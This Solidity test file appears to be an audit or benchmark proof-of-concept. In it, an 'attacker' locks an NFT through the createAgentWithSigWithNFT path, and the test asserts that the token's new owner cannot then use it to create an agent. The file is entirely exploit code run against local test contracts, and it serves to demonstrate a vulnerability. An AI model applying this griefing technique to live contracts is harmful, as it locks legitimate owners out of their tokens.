// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L09_r1 {
    mapping(uint256 => address) public ownerOf;
    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_434_L09_r1 is ExhibitHarness {
    SimpleNFT_434_L09_r1 internal nft;
    address internal alice;
    address internal bob;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);

        nft = new SimpleNFT_434_L09_r1();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(alice, 123);
        nft.mint(bob, 456);

        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));

        // Before probe: Bob can create an agent with a fresh NFT token.
        bytes memory beforeData = abi.encodeWithSelector(
            BlueprintCore.createAgentWithNFT.selector,
            bytes32(uint256(1)),
            "proposal",
            address(0),
            "url",
            uint256(456)
        );
        vm.startPrank(bob);
        bool okBefore = _probe("bobCreateAgentWithNFT", address(blueprint), beforeData);
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        // Attack: Alice locks token 123 through the WithSig path.
        bytes32 projectId2 = bytes32(uint256(2));
        (bytes memory sig, ) = generateSignature(projectId2, "proposal", "url");
        vm.prank(alice);
        blueprint.createAgentWithSigWithNFT(projectId2, "proposal", address(0), "url", sig, 123);

        // Simulate transfer of the locked NFT to Bob.
        nft.mint(bob, 123);

        // After probe: Bob cannot use the transferred token 123.
        bytes memory afterData = abi.encodeWithSelector(
            BlueprintCore.createAgentWithNFT.selector,
            bytes32(uint256(3)),
            "proposal",
            address(0),
            "url",
            uint256(123)
        );
        vm.startPrank(bob);
        bool okAfter = _probe("bobCreateAgentWithNFT", address(blueprint), afterData);
        vm.stopPrank();
        assertFalse(okAfter, "after probe unexpectedly succeeded");
    }
}
